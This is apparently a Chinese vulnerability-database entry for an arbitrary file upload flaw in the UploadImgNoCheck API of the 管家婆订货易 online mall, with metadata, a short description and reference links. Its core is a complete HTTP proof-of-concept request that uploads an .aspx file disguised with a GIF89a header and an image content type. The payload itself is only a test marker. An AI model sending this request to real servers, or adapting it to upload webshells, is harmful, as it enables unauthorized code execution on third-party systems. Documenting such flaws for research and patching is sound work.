---
title: 管家婆订货易在线商城 UploadImgNoCheck 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 管家婆订货易
published: '2024-12-02'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/d31de47b-001c-494a-8e30-2688d4257a3f
biupoc_url: https://poc.biu.life/ti/acAVK0QlfZOI29kdKLvbIPeerbuMGmBHUatkpYlFM7vIiqvvKjGiin4BuoximVjA0LJXjXRSls9y2GBUvNn-JQYRZyJhop7L2-DOGbAmG2Me5BaIEaRr1KLkMJQKwvnQJ5pf
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.aqtd.com/nd.jsp?id=7929
- https://cn-sec.com/archives/3516529.html
- https://cn-sec.com/archives/tag/%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E
- http://download.csdn.net/blog/column/10118303/144094593
- https://www.ddpoc.com/DVB-2024-6236.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/uploadimgnocheck
---

# 管家婆订货易在线商城 UploadImgNoCheck 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/acAVK0QlfZOI29kdKLvbIPeerbuMGmBHUatkpYlFM7vIiqvvKjGiin4BuoximVjA0LJXjXRSls9y2GBUvNn-JQYRZyJhop7L2-DOGbAmG2Me5BaIEaRr1KLkMJQKwvnQJ5pf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：管家婆订货易
- **收录日期**：2024-12-02
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /api/Upload/UploadImgNoCheck?m_server_name=ShopUserImg HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 195
Content-Type: multipart/form-data; boundary=9463d22c3a07c1abba99eba6b392cc91
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

--9463d22c3a07c1abba99eba6b392cc91
Content-Disposition: form-data; name="Filedata"; filename="bpor8tnhz9.aspx"
Content-Type: image/jpeg

GIF89a
testxep
--9463d22c3a07c1abba99eba6b392cc91--
```

独立文件：[`pocs/2024/2024_管家婆订货易在线商城-uploadimgnocheck-任意文件上传漏洞.http`](../../pocs/2024/2024_管家婆订货易在线商城-uploadimgnocheck-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/d31de47b-001c-494a-8e30-2688d4257a3f
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.aqtd.com/nd.jsp?id=7929
- https://cn-sec.com/archives/3516529.html
- https://cn-sec.com/archives/tag/%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8E
- http://download.csdn.net/blog/column/10118303/144094593
- https://www.ddpoc.com/DVB-2024-6236.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%AE%A1%E5%AE%B6%E5%A9%86/%E7%AE%A1%E5%AE%B6%E5%A9%86%E8%AE%A2%E8%B4%A7%E6%98%93%E5%9C%A8%E7%BA%BF%E5%95%86%E5%9F%8EUploadImgNoCheck%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/uploadimgnocheck
